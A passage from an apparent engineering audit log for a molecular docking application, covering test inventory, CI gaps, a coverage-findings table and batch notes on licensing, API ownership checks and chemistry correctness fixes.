| **ui/** | `__init__.py`, `app.py`, `session_keys.py`, **components/** (22 files): `admet_dashboard.py`, `batch_run.py`, `complexity_panel.py`, `export_panel.py`, `help_text.py`, `library_tables.py`, `ligand_detail.py`, `ligand_input.py`, `matrix_results.py`, `onboarding.py`, `plip_panel.py`, `progress_panel.py`, `receptor_input.py`, `result_previews.py`, `results_filters.py`, `results_scope.py`, `results_table.py`, `run_comparison.py`, `station_selector.py`, `structure_viewer.py`, `upgrade_panel.py`, `vs_metrics_panel.py` |
| **validation/** | `__init__.py`, `pdb_validator.py`, `receptor_validation.py`, `smiles_validator.py` |
| **viz/** | `__init__.py`, `chimerax_export.py`, `publication_plots.py` |
| **workflow/** | `__init__.py`, `cache_manager.py`, `complexity_estimate.py`, `duplicate_ligands.py`, `ensemble_io.py`, `pharmacophore_filter.py`, `pre_dock_filter.py`, `results_policy.py`, `results_view.py`, `run_manager.py`, `station_io.py` |
| **workspace/** | `__init__.py`, `demo_loader.py`, `manager.py` |

## 2. Test inventory (`tests/`, 77 `test_*.py` files)

`test_api_server.py`, `test_app_import_smoke.py`, `test_app_save_settings.py`, `test_audit_regressions.py`, `test_audit_trail.py`, `test_aws_batch.py`, `test_batch_checkpoint.py`, `test_batch_csv.py`, `test_batch_pre_dock_dedup.py`, `test_cache_manager.py`, `test_cloud_job_submitter.py`, `test_compose_resolver.py`, `test_complexity_estimate.py`, `test_config_master.py`, `test_covalent_engine.py`, `test_covalent_prep.py`, `test_covalent_routing.py`, `test_customer_deploy_boot.py`, `test_diagnostics_bundle.py`, `test_docker_deps.py`, `test_docking_engine.py`, `test_docking_engine_schema.py`, `test_dry_run_covalent.py`, `test_dry_run_ensemble.py`, `test_dry_run_tier.py`, `test_ensemble_io.py`, `test_ensemble_tools.py`, `test_enantiomer_tools.py`, `test_flexible_receptor_fail_closed.py`, `test_gnina_engine.py`, `test_gnina_routing.py`, `test_grid_box.py`, `test_integration_smoke.py`, `test_license_manager.py`, `test_logging_config.py`, `test_methods_export.py`, `test_module_coverage.py`, `test_multi_chain_prep.py`, `test_orchestrator_cache.py`, `test_orchestrator_crash_manifest.py`, `test_orchestrator_dry_run.py`, `test_orchestrator_ensemble.py`, `test_orchestrator_hbond_filter.py`, `test_orchestrator_manifest.py`, `test_orchestrator_post_dock_hbond.py`, `test_pdb_validation.py`, `test_pharmacophore_config.py`, `test_pharmacophore_filter.py`, `test_pipeline_utils.py`, `test_plip_backfill.py`, `test_plip_ligand_id.py`, `test_plip_scope.py`, `test_pocket_detection.py`, `test_pre_dock_filter.py`, `test_protonation.py`, `test_pdf_export.py`, `test_receptor_paths.py`, `test_receptor_prep_flags.py`, `test_report_export.py`, `test_results_policy.py`, `test_results_visualizations.py`, `test_run_lock.py`, `test_run_manager.py`, `test_scientific_edge_cases.py`, `test_smiles_validation.py`, `test_station_io.py`, `test_station_widget_isolation.py`, `test_streamlit_logging.py`, `test_tautomer_tools.py`, `test_tier.py`, `test_tier_ab_fixes.py`, `test_tier_backlog_fixes.py`, `test_tier_manager.py`, `test_vina_batch_worker.py`, `test_vs_metrics.py`, `test_warhead_presets.py`, `test_workspace_manager.py`

## 3. Coverage map (source → primary test file(s))

| Source module | Test file(s) |
|---------------|--------------|
| `pipeline/orchestrator.py` | `test_orchestrator_*.py` (8 files) |
| `pipeline/docking_engine.py` | `test_docking_engine*.py`, `test_vina_batch_worker.py`, `test_flexible_receptor_fail_closed.py` |
| `pipeline/dry_run.py` | `test_dry_run_*.py`, `test_orchestrator_dry_run.py`, `test_integration_smoke.py` |
| `api/server.py` | `test_api_server.py` |
| `licensing/*` | `test_tier*.py`, `test_license_manager.py`, `test_customer_deploy_boot.py` |
| `workspace/manager.py` | `test_workspace_manager.py` (+ many integration fixtures) |
| `pipeline/cancel.py`, `db/workspace_db.py`, `workflow/duplicate_ligands.py`, `validation/receptor_validation.py` | `test_module_coverage.py` (partial for `receptor_validation`) |
| `ui/app.py` | `test_app_import_smoke.py`, `test_streamlit_logging.py`, `test_diagnostics_bundle.py`, `test_app_save_settings.py` |
| `ui/components/plip_panel.py`, `matrix_results.py` | `test_plip_scope.py`, `test_results_visualizations.py` |
| `ui/components/library_tables.py` | `test_tier_backlog_fixes.py` (partial) |
| `cloud/aws_batch.py`, `cloud/job_submitter.py` | `test_aws_batch.py`, `test_cloud_job_submitter.py` |
| Most other pipeline/chemistry/workflow/export modules | Named or obvious `test_<module>.py` counterparts |

**Ratio:** 77 test files vs 83 non-`__init__` source modules (~93% file-name parity), but **direct import coverage is much lower** for the UI layer and viz.

## 4. CI / conftest summary

| Question | Answer |
|----------|--------|
| Full suite in CI? | **Yes** — `pytest tests/` inside Docker, matrix over `academic` / `pro` / `enterprise` tiers |
| `conftest.py` markers/skips? | **Minimal** — only adds `src/` to `sys.path`; no markers, no fixtures, no collection hooks |
| Registered pytest markers? | **None** in `pyproject.toml` or `pytest.ini` |
| Explicit skips? | **One** conditional `pytest.skip` in `test_pdf_export.py` when `Protein_A` workspace missing |
| Docker tests run? | **Yes** — entire suite runs *inside* `docker compose run`; `test_docker_deps.py` checks ProDy + `mk_prepare_receptor.py` on PATH |
| GPU stack in CI? | **No** — CI builds default `Dockerfile` only; `docker-compose.gpu.yml` / `Dockerfile.gpu` never built; GNINA GPU exercised only via flag logic mocks (`--no_gpu`) |
| Live AWS in CI? | **No** — `test_aws_batch.py` mocks boto3 clients; stub path when env unset |
| Non-pytest CI checks | `scripts/verify_pipeline_e2e.py` (e2e job), `scripts/verify_desktop_launch.sh` (desktop-launch-smoke), Tauri build (tag-only) |

## 5. `test_module_coverage.py` / `test_integration_smoke.py`

| File | Verdict |
|------|---------|
| `test_module_coverage.py` | **Meaningful but misnamed.** Contains real unit tests (cancel + subprocess kill, SQLite upsert, duplicate-SMILES grouping, validation report logic). It is **not** a meta-coverage audit of the package. |
| `test_integration_smoke.py` | **Meaningful but narrow.** Two integration tests wiring `demo_loader` → workspace → `validate_pipeline_config` with a fixture PDB. Exercises real paths; not a superficial import-only smoke. |

## 6. Architectural smells

- **`legacy/`:** No `src/docking_pro/` imports reference `legacy/`; archive excluded from Docker build (`.dockerignore`). Clean separation.
- **Orphaned modules:** No production modules found with zero importers; all UI components route through `ui/app.py`; `viz/*` and `sascorer` are imported by `app.py` / pipeline.
- **Misleading test name:** `test_module_coverage.py` suggests breadth it does not provide.
- **Test pyramid skew:** Strong pipeline/orchestrator/API coverage; **~86% of UI component files** have no direct test imports.

---

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|----|----------|----------|------|---------|---------------------|-------|--------------|
| P12-001 `[FIXED v2026-07-09 — Batch 26]` | High | Customer | Test coverage gaps | **Closed (Batch 26):** UI component helper coverage complete across Batch 23 (5 modules) + Batch 25/25.1 (`export_panel`, `progress_panel`, `vs_metrics_panel`, `help_text`) + intervening UI helper tests + Batch 26 (`results_table`, `receptor_input`, `complexity_panel`). Full Streamlit E2E render paths remain out of scope. | Keep adding helpers only if new UI modules land; residual CI/meta debt tracked under P12-005+. | `src/docking_pro/ui/components/*.py` | Yes — **FIXED** (`tests/test_results_table_helpers.py`, `tests/test_receptor_input_helpers.py`, `tests/test_complexity_panel_helpers.py` + prior suites) |
| P12-002 [FIXED v2026-07-07 — Tier 2 B12] | High | Customer | Test coverage gaps | **`viz/publication_plots.py` and `viz/chimerax_export.py`** have no tests despite being customer-facing export paths wired from `ui/app.py`. Known label/path bugs in audit backlog remain unguarded. | Add unit tests for figure label text, MODEL parsing, and relative-path resolution using tmp_path fixtures. | `viz/publication_plots.py`, `viz/chimerax_export.py` | Yes |
| P12-003 [FIXED v2026-07-07 — Tier 2 B12] | High | Customer | Test coverage gaps | **`chemistry/sascorer.py` and `sa_score/ertl_sascorer.py`** have no tests; SA score feeds pre-dock filtering and ADMET triage. Invalid-SMILES → `None` behavior is unverified. | Add parametrized tests for easy/hard SMILES, invalid input, and score range 1–10. | `chemistry/sascorer.py`, `chemistry/sa_score/ertl_sascorer.py` | Yes |
| P12-004 `[FIXED v2026-07-09 — Batch 26]` | Medium | Customer | Test coverage gaps | **`validation/receptor_validation.py`** is only partially tested (`_parse_flex_residue`, `ValidationReport.overall_pass`); main receptor validation CLI/entry path untested. | Add fixture-PDB tests covering pass/fail checks and flex-residue validation end-to-end. | `validation/receptor_validation.py`, `tests/test_module_coverage.py` | Yes |
| P12-005 | Medium | Both | Test coverage gaps | **`paths.py`** has no dedicated test file; path resolution bugs would surface only indirectly across dozens of tests. | Add `test_paths.py` covering `get_project_root`, station switching, cache clear, and `rel()` edge cases. | `paths.py` | Yes |
| P12-006 | Medium | Vendor | Tech debt & architecture | **`test_module_coverage.py` name/docstring imply package-wide coverage** but file only covers four modules (DP-035). Misleads future auditors. | Rename to `test_cancel_workspace_validation.py` or split into per-module test files matching repo conventions. | `tests/test_module_coverage.py` | No |
| P12-007 | Medium | Vendor | Tech debt & architecture | **`conftest.py` is a one-liner** (sys.path only): no shared fixtures, no marker registry, no tier/docker/gpu/aws categorization. | Extend conftest with shared `tmp_station` fixture and register markers (`docker`, `gpu`, `aws`, `integration`) even if unused today. | `tests/conftest.py`, `pyproject.toml` | No |
| P12-008 | Medium | Vendor | Tech debt & architecture | **CI test execution is fragmented**: full pytest suite plus separate script jobs (`verify_pipeline_e2e.py`, `verify_desktop_launch.sh`) outside pytest collection; results not unified in one report. | Wire e2e script as a pytest session or publish a combined CI test summary artifact. | `.github/workflows/ci.yml`, `scripts/verify_pipeline_e2e.py` | Yes |
| P12-009 `[FIXED v2026-07-13 — GPU customer compose + CI]` | Medium | Both | Test coverage gaps | **GPU Docker stack never exercised in CI.** `test_compose_resolver.py` checks filename resolution only; `Dockerfile.gpu` / GPU GNINA runtime never built or run. | Add a CI job (optional/nightly) that builds `docker-compose.gpu.yml` and runs a mocked or `--no_gpu` GNINA dry-run inside it. | `docker-compose.gpu.yml`, `Dockerfile.gpu`, `.github/workflows/ci.yml` | Yes — `gpu-image-smoke` job builds `Dockerfile.gpu` and runs `--no_gpu` import smoke; customer ships `docker-compose.customer.gpu.yml` |
| P12-010 | Medium | Vendor | Test coverage gaps | **Live cloud backends never tested.** AWS Batch and Slurm paths use mocks/stubs only; regressions in real boto3/Slurm script generation would not be caught pre-release. | Keep mocks for PR CI but add optional integration job with LocalStack or recorded VCR fixtures for submit/poll paths. | `tests/test_aws_batch.py`, `tests/test_cloud_job_submitter.py`, `cloud/aws_batch.py` | Yes |
| P12-011 | Low | Vendor | Tech debt & architecture | **Academic-tier CI runs pytest twice**: full `tests/` then redundant subset (`test_integration_smoke.py` + `test_orchestrator_dry_run.py`). Adds ~duplicate runtime without new signal. | Drop the second pytest invocation or replace it with a faster script-level health check only. | `.github/workflows/ci.yml` L33–37 | No |
| P12-012 | Low | Vendor | Test coverage gaps | **`test_integration_smoke.py` is meaningful but thin** (2 tests): demo load + dry-run only; no post-dock results, export, or tier-gated UI paths. | Expand with one export smoke (CSV/PDF bytes) and one results-scope filter assertion on demo data. | `tests/test_integration_smoke.py` | Yes |
| P12-013 `[WONTFIX — legacy/ cleanly isolated]` | Low | Vendor | Tech debt & architecture | **`legacy/` cleanly isolated** — no production imports, excluded from Docker context. No architectural coupling smell. | Document in test README that `legacy/` is out of pytest scope; no code change required. | `legacy/`, `.dockerignore` | No |
| P12-014 `[FIXED v2026-07-09 — Batch 26]` | Low | Vendor | Test coverage gaps | **`test_pdf_export.py::test_build_pdf_report_protein_a_integration`** depends on checkout `workspaces/Protein_A/` volume mount; skips on `FileNotFoundError`, making pass/fail environment-dependent. | Replace with tmp_path fixture mirroring `test_build_pdf_report_multiple_admet_rows` pattern so CI outcome is deterministic. | `tests/test_pdf_export.py` L64–75 | Yes |
| P12-015 | Low | Vendor | Test coverage gaps | **Desktop Tauri build (`desktop-build` job) runs only on version tags**, not on PRs; Linux desktop regressions can merge undetected. | Add a lightweight `cargo check` / mock build gate on PRs, keeping full bundle for tags only. | `.github/workflows/ci.yml` L98–138 | Yes |

---

### Modules With No Test Coverage Found

*(No `tests/` import of module; excludes `__init__.py` re-exports and constants-only `reference_ligands.py`)*

**Batch 23 (partial P12-001) — now covered:** `results_filters.py` → `tests/test_results_filters.py`; `structure_viewer.py` → `tests/test_structure_viewer.py`; `admet_dashboard.py` → `tests/test_admet_dashboard.py`; `results_scope.py` → `tests/test_results_scope.py`; `batch_run.py` → `tests/test_batch_run_helpers.py`

**Batch 25/25.1 + intervening + Batch 26 — UI list below closed for P12-001** (historical bullets retained for audit trail; do not treat as still-missing):

- `ui/components/complexity_panel.py` → `tests/test_complexity_panel_helpers.py` (Batch 26)
- `ui/components/export_panel.py` → Batch 25
- `ui/components/help_text.py` → Batch 25.1
- `ui/components/ligand_detail.py` / `ligand_input.py` / `onboarding.py` / `result_previews.py` / `run_comparison.py` / `station_selector.py` / `upgrade_panel.py` — dedicated helper tests present
- `ui/components/progress_panel.py` / `vs_metrics_panel.py` → Batch 25.1
- `ui/components/receptor_input.py` → `tests/test_receptor_input_helpers.py` (Batch 26)
- `ui/components/results_table.py` → `tests/test_results_table_helpers.py` (Batch 26)
- `viz/chimerax_export.py` / `viz/publication_plots.py` / `chemistry/sascorer.py` / `chemistry/sa_score/ertl_sascorer.py` — covered under P12-002 / P12-003 `[FIXED]`

**Partial-only coverage (have tests, but not dedicated/meaningful):** `paths.py` (P12-005 still open); other prep/job_store gaps narrowed by later batches

---

### CI Gaps (tests that likely never run)

- **GPU Docker image / GPU GNINA execution** — `Dockerfile.gpu`, `docker-compose.gpu.yml` never built in CI; only CPU Docker + `--no_gpu` flag logic tested.
- **Live AWS Batch / S3 submit-poll cycle** — boto3 fully mocked; no real cloud integration job.
- **Live Slurm submission** — `submit_batch(backend="slurm")` tested only to stub/script-write path when `sbatch` absent.
- **ChimeraX headless rendering** — zero pytest coverage; no CI step invokes ChimeraX.
- **Tauri desktop binary build** — `desktop-build` job gated to `refs/tags/v*` only; PRs skip full desktop bundle.
- **`verify_desktop_launch.sh`** — runs on PR/push but is bash/HTTP health only; not collected by pytest; no Tauri quit/orphan checks.
- **`scripts/verify_pipeline_e2e.py`** — runs in separate `e2e` job, outside `pytest tests/` report; not part of tier matrix.
- **Conditional skip path** — `test_build_pdf_report_protein_a_integration` may skip rather than fail when workspace data absent (environment-dependent).
- **No pytest marker filtering** — because no markers exist, there is no mechanism to *require* optional GPU/AWS jobs even if added later.

## Section A — Fix status (2026-07-07)

Verification: 25 passed (Phase 10 P10-01–P10-05 pytest bundle)

| ID | Status | Batch |
|----|--------|-------|
| P10-01 [FIXED v2026-07-07 — re-verified Phase 10]| FIXED | 2 |
| P10-02 [FIXED v2026-07-07 — re-verified Phase 10]| FIXED | 2 |
| P10-03 [FIXED v2026-07-07 — re-verified Phase 10]| FIXED | B9 |
| P10-04 [FIXED v2026-07-07 — re-verified Phase 10]| FIXED | B9 |
| P10-05 [FIXED v2026-07-07 — re-verified Phase 10]| FIXED | B9 |
| P10-12 [FIXED v2026-07-07]| FIXED | 2 |
| P4-001 [FIXED v2026-07-07 — Batch 20]| FIXED | 3, 19 |
| P4-002 [ALREADY OK — verified 2026-07-07 — Batch 21]| FIXED | 3 |
| P4-003 [FIXED v2026-07-07 — Batch 20]| FIXED | 3, 19 |
| P4-004 [FIXED v2026-07-07 — Batch 20]| FIXED | B4, 19 |
| P4-006 [FIXED v2026-07-07 — Batch 20]| FIXED | B4, 19 |
| P4-007 [FIXED v2026-07-07 — Batch 20]| FIXED | B4, 19 |
| P4-009 [FIXED v2026-07-07 — Batch 20]| FIXED | B4, 19 |
| P4-010 [FIXED v2026-07-07 — Batch 20]| FIXED | B4, 19 |
| P3-002 [ALREADY OK — verified 2026-07-07]| FIXED | 1 |
| P3-001 [FIXED v2026-07-07 — re-verified Batch 20/22]| FIXED | 5 |
| P5-001 [FIXED v2026-07-07]| FIXED | 6 |
| P5-002 [FIXED v2026-07-07]| FIXED | 6 |
| P5-003 [FIXED v2026-07-07]| FIXED | 6 |
| P5-004 [FIXED v2026-07-07]| FIXED | 6 |
| P5-005 [FIXED v2026-07-07]| FIXED | 6 |
| P5-006 [FIXED v2026-07-07]| FIXED | 6 |
| P11-001 [ALREADY OK — verified 2026-07-07]| FIXED | 4 |
| P7-004 [FIXED v2026-07-07 — Batch 20]| FIXED | 7 |
| P7-005 [FIXED v2026-07-07 — Batch 20]| FIXED | 7 |
| P1-004 [FIXED v2026-07-07 — Section A Batch 8]| FIXED | 8 |
| P8-01 [FIXED — re-verified 2026-07-07, Batch 19]| FIXED | 9 |
| P3-004 [FIXED v2026-07-07]| FIXED | 8 |
## Section A — FIXED (verified 25 passed — Phase 10 bundle)
P10-01, P10-02, P10-03, P10-04, P10-05

## Section A — FIXED (verified 145 passed)
P3-002, P10-01, P10-02, P10-12, P4-001, P4-002, P4-003, P3-001, P5-001, P5-002, P5-003, P5-004, P5-005, P5-006,
P11-001, P7-004, P7-005, P1-004, P8-01, P3-004

## Tier 2 (B1–B13) — FIXED (verified 175 passed)
B1: P3-003, P3-016 (+ P3-015 deferred)
B2: P1-001, P1-002, P1-003, P1-008, P3-005, P3-006, P3-010, P3-011
B3: P2-001–P2-005
B4: P4-004–P4-006, P4-009, P4-010, P4-012, P4-005
B5: P8-02–P8-08, P4-014
B6: P6-001–P6-004, P6-007, P6-011
B7: P7-001–P7-003, P7-007–P7-012, P7-008, P7-009
B8: P9-002, P9-004–P9-007, P9-012
B9: P10-03–P10-05, P10-08–P10-10, P10-14
B10: P11-002–P11-005, P3-019
B11: P5-013, P3-008, P3-013, P6-009, P6-010, P8-09
B12: P12-001–P12-003, P1-011, P11-014 (tests only)
B13: P2-008–P2-010, P4-013, P8-10, P8-11, P9-010 (docs only)

## Batch 14 — Science correctness and trust fixes (FIXED, verified 518 passed / 6 skipped / 7 pre-existing unrelated failures)

Re-verification audit (premium sale readiness pass) found H-06 (dev Docker license-bypass, originally addressed by P4-001) was still exploitable in customer deployments because the production/dev gate (`DOCKING_PRO_DEPLOY=customer`) lived only in the plain-text, customer-editable `docker-compose.customer.yml`. It also found ~20 Critical/High silent-fidelity-degradation and failure-transparency gaps with no prior P-xxx ID. Pre-existing test failures (pandas/PDF-dash-encoding/Docker-only-deps issues, confirmed unrelated by isolated reruns) were left as-is per scope.

**H-06 — build-time production marker (closes the P4-001 gap):**
- `Dockerfile` / `Dockerfile.gpu`: `ARG DOCKING_PRO_BUILD_MODE=dev` baked into `/app/.docking_pro_build_mode` in the runtime stage.
- `scripts/publish-image.sh`: passes `--build-arg DOCKING_PRO_BUILD_MODE=customer` for both CPU and GPU builds (the only script producing customer-shipped images).
- `licensing/license_manager.py`: `is_production_deploy()` now returns `True` if the baked marker says `customer`, **in addition to** (not instead of) the existing runtime env vars — a customer can no longer self-grant paid tiers by editing/deleting lines in `docker-compose.customer.yml` or `.env`.
- `docs/DUAL_TRACK.md`: documents the build-time vs runtime distinction for future engineers.
- Outstanding: the v1.0.1 customer image tars in `release/docking-pro-{academic,pro,enterprise}-v1.0.1/` have **not yet been rebuilt** with the new build-arg (no Docker daemon available in the fix session's sandbox) — rebuild with `./scripts/rebuild-all-tiers.sh` and verify via `docker run --rm <image> cat /app/.docking_pro_build_mode` before the next customer release.

**New findings fixed this batch (first identified in this session's audit; no prior P-xxx ID):**
- Exports never surfaced run warnings — `export/report_export.py` gained `build_run_caveats()` / `run_caveats_lines()` / `has_run_caveats()`, wired into CSV comment header, a dedicated "Run Caveats" Excel sheet, a PDF "Run caveats" section (`export/pdf_export.py`), and a caveat-count pointer line in `export/methods_export.py`.
- `pipeline/orchestrator.py`: `post_dock_hbond_skips` and per-target pipeline failures now also call `add_run_warning()` (previously `logger.warning`-only), so they flow into the manifest/export caveats above automatically.
- `pipeline/ligand_prep.py`: Meeko→OpenBabel PDBQT fallback, multi-fragment SMILES desalting, and MMFF94s conformer-optimization fallback now call `add_run_warning()`.
- `pipeline/protein_prep.py`: PDBFixer removing non-water heterogens (metals/cofactors) now calls `add_run_warning()` — material for metalloprotein docking validity.
- `pipeline/covalent_prep.py`: MMFF conjugate-geometry optimization fallback now calls `add_run_warning()`.
- `pipeline/gnina_engine.py`: additive-merge now accepts `param_fingerprint` and warns on a fingerprint mismatch, at parity with the Vina/covalent engines.
- `chemistry/protonation.py`: empty Dimorphite-DL protonation-variant fallback and `max_states` truncation now call `add_run_warning()` (previously silent).
- `api/server.py`: `GET /jobs/{job_id}/results/screening` now re-checks `Feature.REST_API` (previously only the job-submission endpoints did — a tier downgrade after submission left results readable).
- `cloud/aws_batch.py`: `DOCKING_PRO_TIER`/license env vars are now forwarded to AWS Batch `containerOverrides.environment`, so a cloud worker resolves the same tier as the submitter instead of the job definition's own baked-in defaults.

## Batch 15 — P8-04 / P8-05 verification pass (FIXED, verified 524 passed / 8 skipped, 1 pre-existing flaky timing test confirmed unrelated on rerun)

Re-audit of the two remaining Phase 8 API security findings found both already implemented in `src/docking_pro/api/server.py` (landed under Batch 5's "P8-02–P8-08" sweep, but the Findings Table rows were never annotated FIXED and the specific regression tests called out in the "Test to add?" column had not been added verbatim). This batch confirms the fix, closes the documentation gap, and adds the missing tests.

- **P8-04 (IDOR — job ownership scoping):** `POST /jobs` records the submitting caller's `X-API-Key` as `submitted_api_key` on the job record (`server.py:697`). `_assert_job_owner()` (`server.py:178–195`) is called on every read path — `GET /jobs/{job_id}`, `/results`, `/results/screening`, and `/events` — and does a constant-time (`hmac.compare_digest`) comparison of the caller's key against the recorded owner, raising `404` (not `403`) on mismatch so unauthorized callers can't distinguish "not yours" from "doesn't exist." Anonymous-submission edge case (H-07: empty owner previously short-circuited the check and leaked anonymous jobs to any keyed caller) is also closed — two anonymous callers still match each other for single-user/no-auth deployments, but a keyed caller can no longer read an anonymously-submitted job.
- **P8-05 (truncated job ID):** `job_id = str(uuid.uuid4())` (`server.py:688`) already uses the full 36-character UUID4 string (122 bits of entropy) rather than the truncated 12-char slice the finding described.
- **Tests added** (`tests/test_api_server.py`): `test_key_a_cannot_read_job_submitted_by_key_b` — end-to-end regression through the real `POST /jobs` → `GET /jobs/{id}` / `/results` / `/results/screening` flow with two distinct caller-supplied API keys ("key-a", "key-b"), confirming the non-owning key gets `404` on every read endpoint while the owner still gets `200`. (The pre-existing `test_submit_job_returns_queued` and `test_sequential_api_jobs_get_distinct_job_ids` already assert `len(job_id) == 36`, which is strictly stronger than the backlog's requested `>= 32` check, so no separate assertion was needed there.)
- **Verification:** `pytest tests/test_api_server.py -q` → 27 passed. `pytest tests/ -q` → 524 passed, 8 skipped (one run showed `test_run_lock.py::test_concurrent_acquire_second_caller_fails_fast` fail under full-suite thread contention; confirmed pre-existing/unrelated — passes in isolation and on a clean full-suite rerun with no code changes in between).
- Findings Table rows for P8-04 and P8-05 above are now historical (fix predates this batch); no code changes were required beyond the new test.

## Batch 16 — P1-013 / P2-013 / P2-014 / P2-015 / P1-008 science-correctness fixes (FIXED, verified 544 passed / 8 skipped, 1 pre-existing flaky timing test confirmed unrelated on rerun; also verified 544/8 under `DOCKING_PRO_TIER=academic|pro|enterprise`)

Closes the remaining deferred science-correctness gaps from the prior audits. P1-009 (receptor-prep fallback `add_run_warning()` wiring) was re-checked and found **already fully fixed** in an earlier batch (`protein_prep.py`'s PDBFixer→OpenBabel and Meeko→ADFR→OpenBabel ladders both call `add_run_warning()` at every terminal fallback tier, with regression tests in `tests/test_shell_command_safety.py`); no further changes were needed there.

- **P1-013 (native-ligand grid box aggregated across chains/models):** `pipeline/grid_box.py::auto_box_from_native_ligand` previously collected HETATM coordinates for *every* residue matching `ligand_resname` across all chains/models and averaged/bounded them together — on a multi-chain receptor with a repeated ligand resname (e.g. a homodimer with one copy of the ligand per protomer) this silently produced an oversized, mis-centered box spanning both binding sites. Now scopes to a single residue occurrence: the first match in model/chain iteration order by default (with a `logger.warning` when more than one occurrence exists), or an explicit occurrence via the new `ligand_chain` parameter (also threaded through `resolve_docking_box` via a new `receptor_info["native_ligand_chain"]` key). The "ligand not found" `ValueError` path is unchanged. Added `tests/fixtures/multi_chain_ligand.pdb` (two chains, each with its own `LIG` HETATM residue at deliberately distant coordinates) and `tests/test_grid_box.py` cases for: not-found `ValueError`, correct center/size scoped to the first chain only (regression for the aggregation bug), explicit-chain disambiguation, and `resolve_docking_box` honoring `native_ligand_chain`.
- **P2-013 (covalent warhead reaction — first-product-only):** `chemistry/warhead_presets.py::build_conjugate_smiles` always took `products[0][0]` from `RunReactants`, discarding any alternative regio/stereochemical outcomes. Now every returned product set is sanitized, canonicalized, and de-duplicated; if RunReactants yields more than one *distinct* canonical product (e.g. an asymmetric ligand with two non-equivalent warhead sites), `build_conjugate_smiles` raises a `ValueError` describing the ambiguity instead of silently picking an arbitrary one. Symmetric multi-warhead ligands (where every match collapses to the same canonical product) are unaffected. Added tests for both the symmetric (unambiguous) and asymmetric (raises) cases.
- **P2-014 (over-broad acrylamide SMARTS):** `warhead_smarts`/`reaction_smarts` for the `acrylamide` preset matched any alpha,beta-unsaturated primary/secondary amide (`C=CC(=O)N`), including non-warhead Michael acceptors like crotonamide- or cinnamide-style linkers where the terminal alkene carbon is substituted. Tightened to `[CH2]=[CH]C(=O)[NX3;H1,H2]` (and the matching reaction template), requiring a genuinely terminal, unsubstituted vinyl carbon and an amide N with 1–2 H (excluding tertiary amides). Added regression tests confirming crotonamide-/cinnamide-style ligands are now rejected while genuine terminal acrylamides still build correctly.
- **P2-015 (untested chloroacetamide/tether/residue-rejection paths):** Added `tests/test_warhead_presets.py` coverage for `get_warhead_preset("chloroacetamide")`, `list_warhead_presets()`, a full chloroacetamide conjugate build, custom `resolve_tether_options` overrides, `resolve_tether_options("custom")` without an override raising, and `build_conjugate_smiles` rejecting a non-CYS `residue_type`. Writing this test surfaced a **pre-existing, unrelated bug**: the chloroacetamide `reaction_smarts` (`[Cl:1]-[C:2](=[O:3])-[N:4]`) omitted the CH2 between the chlorine and the carbonyl carbon, so it could never match a real chloroacetamide (`Cl-CH2-C(=O)-N`) and `RunReactants` silently returned zero products for every input — the preset was completely non-functional. Fixed the reaction template to `[Cl:1][CH2:2][C:3](=[O:4])[N:5]>>N[C@@H](CS[C:2][C:3](=[O:4])[N:5])` and tightened `warhead_smarts` to `[Cl][CH2]C(=O)[NX3;H1,H2]` to match.
- **P1-008 (no dock-time covalent sanity check):** `pipeline/covalent_engine.py` accepted `warhead`/`covalent_residue` as pure labels with no verification that `conjugate_pdbqt` actually encoded a covalent tether before docking and unconditionally labeling results `docking_mode="covalent"`. Added `verify_covalent_tether()`, a lightweight format-level check that the conjugate PDBQT has Meeko's `BEGIN_RES`/`END_RES` flexible-residue markers and, when a `covalent_residue` token is supplied, that the tethered chain:resnum encoded in the file matches the requested residue. `run_covalent_vina_docking` now runs this check before calling into Vina and refuses to dock (returning a failed `DockingResult` with a descriptive `.error` and an `add_run_warning()`) if it fails — no compute is wasted docking a stale/mis-supplied/plain-ligand PDBQT. `virtual_screening_covalent`'s `docking_mode` assignment now requires *both* `dock_result.success` and a positive runtime (previously runtime alone) before labeling a row `"covalent"`, so a failed sanity check (or any other docking failure) can no longer be mislabeled. Added tests for: valid-tether acceptance, plain-ligand-PDBQT rejection (missing markers), tether-residue-mismatch rejection, `run_covalent_vina_docking` refusing to invoke Vina when the tether is unverified, and `virtual_screening_covalent` marking a failed/unverified dock `"unknown"` rather than `"covalent"`.
- **Verification:** `pytest tests/test_grid_box.py tests/test_warhead_presets.py tests/test_covalent_engine.py -q` → 33 passed. `pytest tests/ -q` → 544 passed, 8 skipped (one run flaked on the pre-existing `test_run_lock.py::test_concurrent_acquire_second_caller_fails_fast` thread-timing test; passes in isolation and on repeat full-suite runs with no code changes in between — confirmed unrelated to this batch, consistent with the same flake noted in Batch 15). Re-ran the full suite with `DOCKING_PRO_TIER=academic`, `DOCKING_PRO_TIER=pro`, and `DOCKING_PRO_TIER=enterprise` set — same result (544 passed / 8 skipped, or 543/8 + the one known flake) for each tier.

## Batch 17 — Deferred Medium-priority UX/QOL fixes (FIXED, verified 570 passed / 8 skipped, 1 pre-existing flaky timing test confirmed unrelated on rerun)

Closes the six Medium-priority UX/QOL findings that were deliberately deferred to a dedicated session in earlier audits (no compute/science-correctness impact, but real user-facing dead ends and trust gaps).

- **Stale temp file on CSV re-upload (`ui/components/ligand_input.py::render_csv_batch_upload`):** The handler cached a temp file path in `session_state` and reused it for *any* subsequent upload under the same widget key, so re-uploading a batch CSV after editing it could silently re-parse the old file's bytes if Streamlit's rerun timing lined up. Now keys the cached temp path to the upload's Streamlit `file_id` (falling back to `(name, size)`); a new/different upload always gets a **fresh** `tempfile.NamedTemporaryFile`, and the previous temp file is deleted from disk before creating the new one. Re-rendering with the *same* unchanged upload still reuses its existing temp path (no churn). Added `tests/test_ligand_input.py::test_reupload_csv_writes_fresh_temp_file_and_removes_stale_one` and `test_reupload_same_file_reuses_temp_path`.
- **Dry-run persisted settings before validation (`ui/app.py`, contradicted `help_text.py`'s `dry_run_validation` copy "Settings are saved automatically when validation passes."):** The dry-run button handler called `_persist_run_config()` — which wrote sidebar settings to `config_master.yaml` via `_save_master_safe()` — *before* calling `validate_pipeline_config()`, so an invalid configuration was saved to disk regardless of the validation outcome. Split the helper into `_sync_run_config()` (syncs sidebar values into the in-memory master config only, no disk write) and `_persist_run_config()` (sync + save, still used by the "Start Docking" button, which intentionally saves unconditionally per its own help text). The dry-run handler now calls `_sync_run_config()` → `validate_pipeline_config()` → and only calls `_save_master_safe()` inside the `if result.ok:` success branch, matching the promised behavior exactly. Added `tests/test_dry_run_persist_ordering.py` (source-level regression asserting `validate_pipeline_config()` precedes `_save_master_safe()` in the dry-run branch, that the save happens inside the `result.ok` block, and that the old unconditional-save helper is not called before validation).
